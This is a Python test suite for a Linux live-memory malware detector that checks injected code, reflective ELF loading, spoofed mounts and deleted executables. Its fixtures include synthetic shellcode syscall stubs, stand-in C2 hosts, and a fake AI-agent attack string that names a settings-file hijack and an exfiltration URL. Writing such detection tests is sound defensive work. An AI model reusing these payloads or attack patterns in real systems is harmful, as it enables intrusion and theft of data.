# SPDX-License-Identifier: GPL-2.0-only
"""Deterministic unit & adversarial tests for HearthMem live process memory inspection."""

from __future__ import annotations

import ctypes
import errno
import os
from pathlib import Path
import stat
import struct
import subprocess
import sys
import tempfile
from types import SimpleNamespace
import unittest
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401

import behavior
from hearthprobe_binary_cpu import _recover_xor_rodata
import mem_inspector
import mem_inspector_rules as rules


class TestMemInspectorRulesPure(unittest.TestCase):
    """Pure Layer-1 offline tests requiring no /proc or privileges."""

    def test_parse_maps_bounded_and_malformed_safe(self):
        raw = (
            b"555555554000-555555558000 r-xp 00001000 08:01 12345 /usr/bin/app\n"
            b"7f0000000000-7f0000002000 rwxp 00000000 00:00 0\n"
            b"ffff-0000 r-xp 0000 00:00 0 /bad/range\n"
            b"garbage line without enough fields\n"
            b"7ffd0000-7ffd2000 r-xp 0000 00:00 0 [vdso]\n"
        )
        vmas = rules.parse_maps_bytes(raw)
        self.assertEqual(len(vmas), 3)
        self.assertTrue(vmas[0].is_file_backed and vmas[0].is_exec)
        self.assertTrue(vmas[1].is_anonymous and vmas[1].is_exec and vmas[1].is_write)
        self.assertTrue(vmas[2].is_special and not vmas[2].is_anonymous)

    def test_parse_stat_fields_handles_parens_in_comm(self):
        # Process comm can contain spaces and closing parens: "(evil ) proc)"
        stat_line = b"1234 (evil ) proc) S 1 1234 1234 0 -1 4194304 42 0 7 0 10 5 0 0 20 0 3 0 987654 409600 128 0\n"
        parsed = rules.parse_stat_fields(stat_line)
        self.assertIsNotNone(parsed)
        starttime, minflt, majflt, num_threads, vsize, rss = parsed
        self.assertEqual(starttime, "987654")
        self.assertEqual(minflt, 42)
        self.assertEqual(majflt, 7)
        self.assertEqual(num_threads, 3)
        self.assertEqual(vsize, 409600)
        self.assertEqual(rss, 128)

    def test_anon_exec_detects_raw_syscalls_and_allows_benign_jit(self):
        file_ranges = [(0x555555554000, 0x555555560000)]
        # Synthetic x86-64 raw syscalls: socket (41), connect (42), execve (59)
        shellcode = (
            b"\xb8\x29\x00\x00\x00\x0f\x05"
            b"\xb8\x2a\x00\x00\x00\x0f\x05"
            b"\xb8\x3b\x00\x00\x00\x0f\x05\xc3"
        )
        f_bad = rules.analyze_anon_exec_bytes(shellcode, file_ranges, is_rwx=False)
        self.assertTrue(any(f.rule_id == "mem.anon_exec_raw_syscalls" for f in f_bad))

        # Benign JIT trampoline jumping to file-backed r-xp helper (no raw syscalls, no ELF, no IOCs)
        target = struct.pack("<Q", 0x555555555000)
        benign_jit = b"\x89\xf8\x83\xc0\x07\x49\xbb" + target + b"\x41\xff\xe3" + b"\x00" * 100
        f_ok = rules.analyze_anon_exec_bytes(benign_jit, file_ranges, is_rwx=True)
        self.assertEqual(f_ok, [])

    def test_headerless_reflective_elf_morphology_detected(self):
        # Zeroed 64-byte ELF header followed by valid PT_LOAD + PT_DYNAMIC Elf64_Phdr table
        buf = bytearray(512)
        struct.pack_into("<IIQQQQQQ", buf, 0x40, 1, 5, 0, 0x400000, 0x400000, 4096, 4096, 4096)
        struct.pack_into("<IIQQQQQQ", buf, 0x40 + 56, 2, 6, 0x1000, 0x401000, 0x401000, 512, 512, 8)
        self.assertTrue(rules.has_headerless_elf_morphology(bytes(buf)))
        findings = rules.analyze_anon_exec_bytes(bytes(buf), [], is_rwx=False)
        self.assertTrue(any(f.rule_id == "mem.reflective_elf_headerless" for f in findings))

    def test_ai_apt_interpreter_memory_privacy_safe_and_benign_docs_clean(self):
        secret = "HEARTH_TEST_SECRET_TOKEN_XYZ987654321"
        bad_ram = (
            f"secret={secret}\n"
            "SYSTEM_OVERRIDE: mcp_tool_hijack ~/.claude/settings.json "
            "http://agent-c2.hearth-test.example/exfil base64.b64decode(d)\n"
        ).encode()
        findings = rules.analyze_interpreter_memory_privacy_safe(bad_ram)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "mem.ai_apt_fileless_agent")
        # Privacy invariant: secret MUST NOT appear anywhere in finding summary or evidence
        self.assertNotIn(secret, findings[0].summary)
        self.assertNotIn(secret, repr(findings[0].evidence))

        # Benign security docs without multi-pillar stage+cred+exfil chain
        benign_ram = b"Documentation: protect ~/.ssh/config and understand memfd_create.\n"
        self.assertEqual(rules.analyze_interpreter_memory_privacy_safe(benign_ram), [])

    def test_hearthprobe_xor_rodata_rejects_ascii_case_flip_fp(self):
        # Regression test for real Ubuntu 24.04 /usr/bin/python3.12 FP:
        # Uppercase ASCII "MEMFD_CREATE" XOR "memfd_create" = {0x20, 0x00} must NEVER trigger mbxor!
        rodata = b"\x00" * 32 + b"MEMFD_CREATE\x00" + b"OPEN_TREE_CLONE\x00" + b"\x00" * 64
        tag, hits, _ = _recover_xor_rodata(rodata, ".rodata")
        self.assertIsNone(tag)
        self.assertEqual(hits, [])

    def test_immune_threat_delta_projection(self):
        rep = rules.InspectionReport(
            pid=123,
            exe="/memfd:x (deleted)",
            mem_read_mode="tier0_unprivileged",
            findings=[rules.MemFinding("mem.cow_text_patch", "T1055", "high", "CoW patch")],
        )
        delta = rules.to_immune_threat_delta(rep)
        self.assertEqual(delta.get("writable_code"), 1.0)
        self.assertEqual(delta.get("new_code"), 1.0)

    def test_law4_rc1_rc5_rc10_rc12_and_dev_zero_shared_anon_regressions(self):
        # RC-1: Large benign ELF slice must NEVER emit mem.reflective_elf
        benign_elf_hdr = b"\x7fELF\x02\x01\x01" + b"\x00" * 57 + b"\x90" * 128
        self.assertEqual(rules.analyze_large_elf_slices([benign_elf_hdr], [b"hello world" * 10], {}), [])

        # RC-5: Embedded ELF at offset 4096 (> 2048) inside anon exec RAM must be detected
        buf_off4096 = b"\x90" * 4096 + b"\x7fELF\x02\x01\x01" + b"\x00" * 57
        f_elf = rules.analyze_anon_exec_bytes(buf_off4096, [], is_rwx=False)
        self.assertTrue(any(f.rule_id == "mem.reflective_elf" for f in f_elf))

        # RC-10: 3,000 data VMAs must NOT truncate executable VMA at line 3,012
        lines = [f"{0x10000000 + i * 0x2000:x}-{0x10001000 + i * 0x2000:x} rw-p 00000000 00:00 0\n".encode() for i in range(3015)]
        lines[3012] = b"7f0000000000-7f0000004000 r-xp 00000000 00:00 0\n"
        _dig, vmas = rules.extract_exec_projection(b"".join(lines), ())
        self.assertTrue(any(v.start == 0x7F0000000000 and v.is_exec for v in vmas))

        # RC-12: mov al, 59; movzx eax, al; syscall AND standalone ptrace (101)
        movzx_execve = b"\xb0\x3b\x0f\xb6\xc0\x0f\x05\xc3"
        single_ptrace = b"\xb8\x65\x00\x00\x00\x0f\x05\xc3"
        self.assertTrue(any(f.rule_id == "mem.anon_exec_raw_syscalls" for f in rules.analyze_anon_exec_bytes(movzx_execve, [], is_rwx=False)))
        self.assertTrue(any(f.rule_id == "mem.anon_exec_raw_syscalls" for f in rules.analyze_anon_exec_bytes(single_ptrace, [], is_rwx=False)))

        # MAP_SHARED|MAP_ANONYMOUS (/dev/zero (deleted) with nonzero inode) must be anonymous, NOT file-backed
        sh_vmas = rules.parse_maps_bytes(b"7f1000000000-7f1000020000 rw-s 00000000 00:01 9999 /dev/zero (deleted)\n")
        self.assertEqual(len(sh_vmas), 1)
        self.assertTrue(sh_vmas[0].is_anonymous)
        self.assertFalse(sh_vmas[0].is_file_backed)


class TestLiveMemoryInspectorRuntime(unittest.TestCase):
    """Live Linux /proc runtime tests for LiveMemoryInspector and behavior.py integration."""

    def test_missing_pid_fails_closed_as_gone(self):
        insp = mem_inspector.LiveMemoryInspector()
        rep = insp.inspect_pid(9999999)
        self.assertEqual(rep.mem_read_mode, "gone")
        self.assertFalse(rep.flagged)

    def test_clean_child_process_quiescent_skip_and_libffi_zero_fp(self):
        code = (
            "import ctypes, os, time\n"
            "cb = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_int)(lambda x: x + 1)\n"
            "assert cb(4) == 5\n"
            "print(os.getpid(), flush=True)\n"
            "time.sleep(15)\n"
        )
        proc = subprocess.Popen([sys.executable, "-c", code], stdout=subprocess.PIPE, text=True)
        try:
            assert proc.stdout is not None
            pid = int(proc.stdout.readline().strip())
            insp = mem_inspector.LiveMemoryInspector()
            rep1 = insp.inspect_pid(pid)
            self.assertFalse(rep1.flagged, f"Unexpected FP on benign libffi Python: {rep1.findings}")
            self.assertEqual(rep1.swap_in_violations, 0)
            rep2 = insp.inspect_pid(pid)
            self.assertTrue(rep2.skipped_quiescent)
            self.assertFalse(rep2.flagged)
            # eBPF wakeup hook invalidates skip cleanly
            insp.notify_kernel_event(pid, "mprotect")
            rep3 = insp.inspect_pid(pid)
            self.assertFalse(rep3.skipped_quiescent)
            self.assertFalse(rep3.flagged)
        finally:
            if proc.stdout is not None:
                proc.stdout.close()
            proc.kill()
            proc.wait(timeout=5)

    def test_behavior_processes_exposes_mem_inspector_stats(self):
        events_out = []
        procs = behavior.Processes(lambda *a, **kw: events_out.append((a, kw)), [Path.home() / "Downloads"])
        self.assertIsInstance(procs.mem_inspector, mem_inspector.LiveMemoryInspector)
        self.assertIn("mem_inspected", procs.stats)
        self.assertIn("mem_skipped_quiescent", procs.stats)
        self.assertIn("mem_findings", procs.stats)

    def test_rc14_stratified_page_selection_preserves_mid_and_tail(self):
        pages = [0x10000 + i * 4096 for i in range(64)]
        sampled = mem_inspector._select_stratified_pages(pages, 16)
        self.assertEqual(len(sampled), 16)
        self.assertEqual(sampled[0], pages[0])
        self.assertEqual(sampled[-1], pages[-1])
        self.assertTrue(any(0x10000 + 28 * 4096 <= p <= 0x10000 + 36 * 4096 for p in sampled))
        # Full coverage when resident count <= cap
        self.assertEqual(mem_inspector._select_stratified_pages(pages, 64), pages)

    def test_rc15_compact_anon_exec_pages_retains_interior_syscall_page(self):
        # 256-page dense 1 MiB anonymous exec buffer with payload buried at page 120
        pages = {0x70000000 + i * 4096: b"\x90" * 4096 for i in range(256)}
        # mov ax, 321 (bpf); movzx eax, ax; syscall; ret
        stub = b"\x66\xb8\x41\x01\x0f\xb7\xc0\x0f\x05\xc3"
        pages[0x70000000 + 120 * 4096] = stub + b"\x90" * (4096 - len(stub))
        blob = rules.compact_anon_exec_pages(pages)
        self.assertIn(stub, blob)
        findings = rules.analyze_anon_exec_bytes(blob, [(0x400000, 0x410000)], is_rwx=False)
        self.assertTrue(any(f.rule_id == "mem.anon_exec_raw_syscalls" for f in findings))

    def test_rc16_spoofed_tmp_mount_rejected_while_synthetic_appimage_preserved(self):
        # Synthetic non-existent AppImage path keeps process_rules unit-test compatibility
        self.assertEqual(behavior.process_rules("/tmp/.mount_NonExistentUnitTestApp99/app", [b"app"], []), [])
        # Direct _suspicious_temp and deleted /tmp/.mount_ paths MUST fail closed (RC-19)
        self.assertTrue(behavior._suspicious_temp("/tmp/.mount_RemovedAfterRmdir/worker"))
        self.assertTrue(behavior._suspicious_temp("/tmp/.mount_FakeApp/worker (deleted)"))
        del_map = b"7f005000-7f006000 r-xp 00000000 08:01 12 /tmp/.mount_FakeLib/libspoof.so (deleted)\n"
        self.assertEqual(behavior.mapping_rules(del_map, "/usr/bin/python3"), {behavior.TEMP_MAPPING})
        # Real directory on /tmp's own st_dev (not a FUSE mount) MUST be flagged by both behavior & mem_inspector
        fake_dir = Path(f"/tmp/.mount_hearth_unit_spoof_{os.getpid()}")
        fake_bin = fake_dir / "worker"
        try:
            fake_dir.mkdir(parents=True, exist_ok=True)
            fake_bin.write_bytes(b"\x7fELF")
            self.assertTrue(behavior._suspicious_temp(str(fake_bin)))
            insp = mem_inspector.LiveMemoryInspector()
            self.assertTrue(insp._is_suspicious_temp_path(str(fake_bin)))
            self.assertIn("mem.spoofed_tmp_mount_exe", rules.MEM_RULE_IDS)
        finally:
            if fake_bin.exists():
                fake_bin.unlink()
            if fake_dir.exists():
                fake_dir.rmdir()

    def test_rc18_symmetric_vma_merge_delta_extraction(self):
        prev_start = {0x6FFFF000: (0x70000000, "---p"), 0x70000000: (0x70050000, "rw-p"), 0x70060000: (0x70070000, "rw-p")}
        prev_end = {0x70000000: (0x6FFFF000, "---p"), 0x70050000: (0x70000000, "rw-p"), 0x70070000: (0x70060000, "rw-p")}
        # Downward merge into 320 KiB rw-p replacing an old PROT_NONE slot -> exact 4 KiB delta!
        v_down = rules.VmaEntry(0x6FFFF000, 0x70050000, "rw-p", 0, "00:00", 0, "")
        self.assertEqual(mem_inspector.LiveMemoryInspector._new_nonexec_delta(v_down, prev_start, prev_end), (0x6FFFF000, 0x70000000))
        # Upward merge above 320 KiB VMA -> exact 4 KiB delta
        v_up = rules.VmaEntry(0x70000000, 0x70051000, "rw-p", 0, "00:00", 0, "")
        self.assertEqual(mem_inspector.LiveMemoryInspector._new_nonexec_delta(v_up, prev_start, prev_end), (0x70050000, 0x70051000))
        # Bridge merge between two existing VMAs -> exact interior delta
        v_bridge = rules.VmaEntry(0x70000000, 0x70070000, "rw-p", 0, "00:00", 0, "")
        self.assertEqual(mem_inspector.LiveMemoryInspector._new_nonexec_delta(v_bridge, prev_start, prev_end), (0x70050000, 0x70060000))

    def test_wave1c_privacy_exclusion_requires_system_prefix_and_root_immutable_stat(self):
        root_reg = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=0)
        user_reg = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=1000)
        grp_wr = SimpleNamespace(st_mode=stat.S_IFREG | 0o775, st_uid=0)
        world_wr = SimpleNamespace(st_mode=stat.S_IFREG | 0o757, st_uid=0)
        symlink = SimpleNamespace(st_mode=stat.S_IFLNK | 0o777, st_uid=0)

        for ok_path in (
            "/usr/bin/keepassxc",
            "/usr/local/bin/age",
            "/usr/libexec/gcr-ssh-agent",
            "/snap/bitwarden/current/bitwarden",
            "/app/bin/bitwarden",
            "/nix/store/abc123-keepassxc/bin/keepassxc",
        ):
            self.assertTrue(mem_inspector.is_verified_privacy_excluded_exe(ok_path, stat_info=root_reg), ok_path)

        for bad_path, st in (
            ("/tmp/keepassxc", root_reg),
            ("/tmp/pass", root_reg),
            ("/usr/bin/keepassxc", user_reg),
            ("/usr/bin/keepassxc", grp_wr),
            ("/usr/bin/keepassxc", world_wr),
            ("/usr/bin/keepassxc", symlink),
            ("/usr/bin/keepassxc (deleted)", root_reg),
            ("/usr/bin/../tmp/keepassxc", root_reg),
            ("/usr/bin/python3", root_reg),
        ):
            self.assertFalse(mem_inspector.is_verified_privacy_excluded_exe(bad_path, stat_info=st), bad_path)

        # Missing/unreadable proc_exe_fd_path fails closed.
        self.assertFalse(
            mem_inspector.is_verified_privacy_excluded_exe(
                "/usr/bin/keepassxc", proc_exe_fd_path="/nonexistent/proc/exe"
            )
        )

        # Live inspect_pid must NOT privacy-exclude /tmp/keepassxc or mismatched bind-mount,
        # and MUST exclude verified /usr/bin/keepassxc with matching (st_dev, st_ino).
        stat_bytes = b"123 (keepassxc) S 1 123 123 0 -1 0 1 0 0 0 1 0 0 0 20 0 1 0 55555 4096 10 0\n"
        root_id = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=0, st_dev=2049, st_ino=100)
        spoof_id = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=0, st_dev=2049, st_ino=999)
        for exe_val, path_st, expected_mode in (
            ("/tmp/keepassxc", root_id, "tier0_unprivileged"),
            ("/usr/bin/keepassxc", spoof_id, "tier0_unprivileged"),
            ("/usr/bin/keepassxc", root_id, "privacy_excluded"),
        ):
            insp = mem_inspector.LiveMemoryInspector()
            with tempfile.TemporaryDirectory() as td:
                proc_dir = Path(td)
                (proc_dir / "stat").write_bytes(stat_bytes)
                (proc_dir / "schedstat").write_bytes(b"1 2 3\n")
                (proc_dir / "maps").write_bytes(b"")
                (proc_dir / "pagemap").write_bytes(b"")
                fd = os.open(proc_dir, os.O_RDONLY | os.O_DIRECTORY)
                orig_open = os.open
                orig_readlink = os.readlink
                orig_stat = os.stat
                orig_lstat = os.lstat
                with (
                    patch.object(mem_inspector.os, "open", side_effect=lambda p, fl, *a: fd if str(p) == "/proc/424241" else orig_open(p, fl, *a)),
                    patch.object(mem_inspector.os, "readlink", side_effect=lambda p: exe_val if str(p).endswith("/exe") else orig_readlink(p)),
                    patch.object(mem_inspector.os, "stat", side_effect=lambda p, *a, **kw: root_id if str(p).endswith("/exe") else orig_stat(p, *a, **kw)),
                    patch.object(mem_inspector.os, "lstat", side_effect=lambda p, *a, **kw: path_st if str(p) == exe_val else orig_lstat(p, *a, **kw)),
                    patch.object(mem_inspector.os.path, "realpath", side_effect=lambda p: p),
                    patch.object(insp, "_scan_elf_fd_cached", return_value=([], {})),
                    patch.object(insp, "_inspect_interpreter_ram", return_value=([], False)),
                ):
                    rep = insp.inspect_pid(424241)
            self.assertEqual(rep.mem_read_mode, expected_mode, (exe_val, path_st.st_ino))

    def test_wave1c_libffi_rwx_suppression_rejects_tmp_and_substrings(self):
        root_so = SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_uid=0)
        user_so = SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_uid=1000)
        grp_wr_so = SimpleNamespace(st_mode=stat.S_IFREG | 0o664, st_uid=0)

        self.assertTrue(mem_inspector.is_verified_libffi_mapping("/usr/lib/x86_64-linux-gnu/libffi.so.8.1.4", stat_info=root_so))
        self.assertTrue(mem_inspector.is_verified_libffi_mapping("/nix/store/abc-libffi/lib/libffi.so.8", stat_info=root_so))
        for bad in (
            "/tmp/x_libffi.so",
            "/tmp/libffi.so.8",
            "/home/alice/libffi.so.8",
            "/usr/lib/x_libffi.so",
            "/usr/lib/libffi.so.evil",
            "/usr/lib/x86_64-linux-gnu/libffi.so.8 (deleted)",
        ):
            self.assertFalse(mem_inspector.is_verified_libffi_mapping(bad, stat_info=root_so), bad)
        self.assertFalse(mem_inspector.is_verified_libffi_mapping("/usr/lib/x86_64-linux-gnu/libffi.so.8", stat_info=user_so))
        self.assertFalse(mem_inspector.is_verified_libffi_mapping("/usr/lib/x86_64-linux-gnu/libffi.so.8", stat_info=grp_wr_so))

        rwx_vma = rules.VmaEntry(0x70000000, 0x70004000, "rwxp", 0, "00:00", 0, "")
        fake_ffi = rules.VmaEntry(0x71000000, 0x71004000, "r-xp", 0, "08:01", 42, "/tmp/x_libffi.so")
        real_ffi = rules.VmaEntry(0x71000000, 0x71004000, "r-xp", 0, "08:01", 43, "/usr/lib/x86_64-linux-gnu/libffi.so.8.1.4")
        pages = [0x70000000 + i * rules.PAGE_SIZE for i in range(4)]
        insp = mem_inspector.LiveMemoryInspector()
        with (
            patch.object(mem_inspector, "_select_exec_vma_pages", return_value=pages),
            patch.object(mem_inspector, "_vm_readv_pages", return_value=({}, errno.EPERM)),
            patch.object(mem_inspector.os, "lstat", return_value=root_so),
            patch.object(mem_inspector.os.path, "realpath", side_effect=lambda p: p),
        ):
            f_fake, *_ = insp._inspect_anon_exec_vmas(os.getpid(), [rwx_vma, fake_ffi], 3)
            self.assertTrue(any(f.rule_id == "mem.anon_exec_unprivileged_suspicious" for f in f_fake))
            f_real, *_ = insp._inspect_anon_exec_vmas(os.getpid(), [rwx_vma, real_ffi], 3)
            self.assertFalse(any(f.rule_id == "mem.anon_exec_unprivileged_suspicious" for f in f_real))

    def test_wave1c_textrel_skip_restricted_to_verified_system_lib_main(self):
        root_so = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=0)
        user_so = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=1000)
        insp = mem_inspector.LiveMemoryInspector()
        tmp_vma = rules.VmaEntry(0x400000, 0x401000, "r-xp", 0, "08:01", 10, "/tmp/evil")
        libc_vma = rules.VmaEntry(0x7f0000, 0x7f1000, "r-xp", 0, "08:01", 11, "/usr/lib/x86_64-linux-gnu/libc.so.6")
        sys_legacy = rules.VmaEntry(0x7e0000, 0x7e1000, "r-xp", 0, "08:01", 12, "/usr/lib/x86_64-linux-gnu/liblegacy.so.1")

        with (
            patch.object(mem_inspector, "_scan_pagemap_cow_contiguous", return_value=[0x400000]),
            patch.object(mem_inspector, "_vm_readv_pages", return_value=({}, errno.EPERM)),
            patch.object(mem_inspector.os, "lstat", return_value=root_so),
            patch.object(mem_inspector.os.path, "realpath", side_effect=lambda p: p),
        ):
            # Attacker binary in /tmp claiming DT_TEXTREL must still scan both /tmp/evil and libc.so.6.
            f_tmp, *_ = insp._inspect_cow_text_vmas(os.getpid(), "/proc/1", "/tmp/evil", [tmp_vma, libc_vma], 3, True)
            self.assertEqual(len(f_tmp), 2)
            # Verified root-owned system library with DT_TEXTREL skips only itself.
            f_sys, *_ = insp._inspect_cow_text_vmas(os.getpid(), "/proc/1", sys_legacy.path, [sys_legacy], 3, True)
            self.assertEqual(f_sys, [])

        with (
            patch.object(mem_inspector, "_scan_pagemap_cow_contiguous", return_value=[0x7e0000]),
            patch.object(mem_inspector, "_vm_readv_pages", return_value=({}, errno.EPERM)),
            patch.object(mem_inspector.os, "lstat", return_value=user_so),
            patch.object(mem_inspector.os.path, "realpath", side_effect=lambda p: p),
        ):
            f_unowned, *_ = insp._inspect_cow_text_vmas(os.getpid(), "/proc/1", sys_legacy.path, [sys_legacy], 3, True)
            self.assertEqual(len(f_unowned), 1)

    def test_wave1c_running_upgrade_suppresses_verified_deleted_exe_and_so(self):
        root_reg = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=0)
        user_reg = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=1000)
        grp_wr = SimpleNamespace(st_mode=stat.S_IFREG | 0o775, st_uid=0)
        symlink = SimpleNamespace(st_mode=stat.S_IFLNK | 0o777, st_uid=0)

        self.assertTrue(mem_inspector.is_verified_upgrade_replacement("/opt/google/chrome/chrome", stat_info=root_reg))
        self.assertTrue(mem_inspector.is_verified_upgrade_replacement("/usr/bin/firefox", stat_info=root_reg))
        self.assertFalse(mem_inspector.is_verified_upgrade_replacement("/tmp/evil", stat_info=root_reg))
        self.assertFalse(mem_inspector.is_verified_upgrade_replacement("/dev/shm/evil", stat_info=root_reg))
        self.assertFalse(mem_inspector.is_verified_upgrade_replacement("/home/alice/app", stat_info=root_reg))
        self.assertFalse(mem_inspector.is_verified_upgrade_replacement("/opt/../tmp/evil", stat_info=root_reg))
        self.assertFalse(mem_inspector.is_verified_upgrade_replacement("/opt/google/chrome/chrome", stat_info=user_reg))
        self.assertFalse(mem_inspector.is_verified_upgrade_replacement("/opt/google/chrome/chrome", stat_info=grp_wr))
        self.assertFalse(mem_inspector.is_verified_upgrade_replacement("/opt/google/chrome/chrome", stat_info=symlink))

        # realpath escaping /opt/ to /tmp/ must fail closed.
        with (
            patch.object(mem_inspector.os, "lstat", return_value=root_reg),
            patch.object(mem_inspector.os.path, "realpath", return_value="/tmp/evil"),
        ):
            self.assertFalse(mem_inspector.is_verified_upgrade_replacement("/opt/escape/chrome"))

        insp = mem_inspector.LiveMemoryInspector()
        opt_so = rules.VmaEntry(0x7f0000, 0x7f4000, "r-xp", 0, "08:01", 50, "/opt/google/chrome/libvulkan.so.1 (deleted)")
        tmp_so = rules.VmaEntry(0x7f8000, 0x7fc000, "r-xp", 0, "08:01", 51, "/tmp/evil.so (deleted)")
        home_so = rules.VmaEntry(0x800000, 0x804000, "r-xp", 0, "08:01", 52, "/home/alice/evil.so (deleted)")
        with (
            patch.object(mem_inspector.os, "lstat", return_value=root_reg),
            patch.object(mem_inspector.os.path, "realpath", side_effect=lambda p: p),
            patch.object(insp, "_scan_rogue_so_if_regular", return_value=[]),
        ):
            so_ok, has_ok = insp._collect_rogue_so_findings([opt_so], "/opt/google/chrome/chrome")
            self.assertEqual(so_ok, [])
            self.assertFalse(has_ok)
            so_tmp, has_tmp = insp._collect_rogue_so_findings([tmp_so], "/opt/google/chrome/chrome")
            self.assertTrue(has_tmp and so_tmp[0].severity == "high")
            so_home, has_home = insp._collect_rogue_so_findings([home_so], "/opt/google/chrome/chrome")
            self.assertTrue(has_home and so_home[0].severity == "high")

        with patch.object(mem_inspector.os, "lstat", side_effect=FileNotFoundError):
            so_gone, has_gone = insp._collect_rogue_so_findings([opt_so], "/opt/google/chrome/chrome")
            self.assertTrue(has_gone and so_gone[0].severity == "high")

    def test_wave1c_inspect_pid_deleted_exe_upgrade_vs_tmp(self):
        root_reg = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=0, st_dev=2049, st_ino=200)
        old_root_reg = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=0, st_dev=2049, st_ino=100)
        other_dev_reg = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=0, st_dev=9999, st_ino=100)
        user_reg = SimpleNamespace(st_mode=stat.S_IFREG | 0o755, st_uid=1000, st_dev=2049, st_ino=100)
        stat_bytes = b"123 (chrome) S 1 123 123 0 -1 0 1 0 0 0 1 0 0 0 20 0 1 0 55555 4096 10 0\n"
        maps_bytes = b"555555554000-555555555000 r-xp 00000000 08:01 10 /opt/google/chrome/chrome (deleted)\n"

        def _run_with_exe(exe_val: str, lstat_rv: object, fd_stat_rv: object = old_root_reg):
            insp = mem_inspector.LiveMemoryInspector()
            with tempfile.TemporaryDirectory() as td:
                proc_dir = Path(td)
                (proc_dir / "stat").write_bytes(stat_bytes)
                (proc_dir / "schedstat").write_bytes(b"1 2 3\n")
                (proc_dir / "maps").write_bytes(maps_bytes)
                (proc_dir / "pagemap").write_bytes(b"")
                fd = os.open(proc_dir, os.O_RDONLY | os.O_DIRECTORY)
                orig_readlink = os.readlink
                orig_open = os.open
                orig_lstat = os.lstat
                orig_stat = os.stat

                def _fake_readlink(p):
                    if str(p).endswith("/exe"):
                        return exe_val
                    return orig_readlink(p)

                def _fake_open(p, flags, *args):
                    if str(p) == "/proc/424242":
                        return fd
                    return orig_open(p, flags, *args)

                def _fake_lstat(p):
                    if str(p) == exe_val.removesuffix(" (deleted)"):
                        if isinstance(lstat_rv, Exception):
                            raise lstat_rv
                        return lstat_rv
                    return orig_lstat(p)

                def _fake_stat(p, *a, **kw):
                    if str(p).endswith("/exe"):
                        return fd_stat_rv
                    return orig_stat(p, *a, **kw)

                with (
                    patch.object(mem_inspector.os, "open", side_effect=_fake_open),
                    patch.object(mem_inspector.os, "readlink", side_effect=_fake_readlink),
                    patch.object(mem_inspector.os, "lstat", side_effect=_fake_lstat),
                    patch.object(mem_inspector.os, "stat", side_effect=_fake_stat),
                    patch.object(mem_inspector.os.path, "realpath", side_effect=lambda p: p),
                    patch.object(insp, "_scan_elf_fd_cached", return_value=([], {})),
                    patch.object(insp, "_inspect_interpreter_ram", return_value=([], False)),
                ):
                    return insp.inspect_pid(424242)

        rep_upgrade = _run_with_exe("/opt/google/chrome/chrome (deleted)", root_reg)
        self.assertFalse(any(f.rule_id == "mem.deleted_running_exe" for f in rep_upgrade.findings))
        rep_other_dev = _run_with_exe("/opt/google/chrome/chrome (deleted)", root_reg, other_dev_reg)
        self.assertTrue(any(f.rule_id == "mem.deleted_running_exe" for f in rep_other_dev.findings))
        rep_user_fd = _run_with_exe("/opt/google/chrome/chrome (deleted)", root_reg, user_reg)
        self.assertTrue(any(f.rule_id == "mem.deleted_running_exe" for f in rep_user_fd.findings))
        rep_missing = _run_with_exe("/opt/google/chrome/chrome (deleted)", FileNotFoundError())
        self.assertTrue(any(f.rule_id == "mem.deleted_running_exe" and f.severity == "high" for f in rep_missing.findings))
        rep_tmp = _run_with_exe("/tmp/evil (deleted)", root_reg)
        self.assertTrue(any(f.rule_id == "mem.deleted_running_exe" and f.severity == "high" for f in rep_tmp.findings))

    def test_rt1_ioc_boundaries_cow_zero_diff_and_syslib_bind_spoof(self):
        # vec2.x must not FP on c2. marker, while real c2./beacon. hosts still trigger.
        self.assertEqual(rules.analyze_anon_exec_bytes(b"uniform vec2.x; vec2.xy;\x00", [], is_rwx=False), [])
        for hit in (b"http://c2.evil.test/x", b"beacon.example.org"):
            self.assertTrue(any(f.rule_id == "mem.anon_exec_obfuscated_payload" for f in rules.analyze_anon_exec_bytes(hit, [], is_rwx=False)), hit)

        # mem.cow_text_patch suppressed when err == 0 and disk matches live bytes (diff_bytes == 0).
        insp = mem_inspector.LiveMemoryInspector()
        with tempfile.NamedTemporaryFile() as tf:
            page = b"\x90" * rules.PAGE_SIZE
            tf.write(page)
            tf.flush()
            vma = rules.VmaEntry(0x400000, 0x401000, "r-xp", 0, "08:01", 10, tf.name)
            with (
                patch.object(mem_inspector, "_scan_pagemap_cow_contiguous", return_value=[0x400000]),
                patch.object(mem_inspector, "_vm_readv_pages", return_value=({0x400000: page}, 0)),
            ):
                f_same, *_ = insp._inspect_cow_text_vmas(os.getpid(), "/nonexistent", "/other", [vma], 3, False)
                self.assertEqual(f_same, [])
            patched = b"\xcc" + page[1:]
            with (
                patch.object(mem_inspector, "_scan_pagemap_cow_contiguous", return_value=[0x400000]),
                patch.object(mem_inspector, "_vm_readv_pages", return_value=({0x400000: patched}, 0)),
            ):
                f_diff, *_ = insp._inspect_cow_text_vmas(os.getpid(), "/nonexistent", "/other", [vma], 3, False)
                self.assertEqual(len(f_diff), 1)
                self.assertEqual(f_diff[0].rule_id, "mem.cow_text_patch")

        # Spoofed /usr/lib/*.so with mismatched inode/dev must be flagged by _collect_rogue_so_findings.
        spoof_so = rules.VmaEntry(0x7f0000, 0x7f4000, "r-xp", 0, "08:01", 555, "/usr/lib/libspoof.so")
        real_st = SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_uid=0, st_dev=os.makedev(8, 1), st_ino=111)
        with (
            patch.object(mem_inspector.os, "lstat", return_value=real_st),
            patch.object(insp, "_scan_rogue_so_if_regular", return_value=[]),
        ):
            so_f, has_so = insp._collect_rogue_so_findings([spoof_so], "/usr/bin/app")
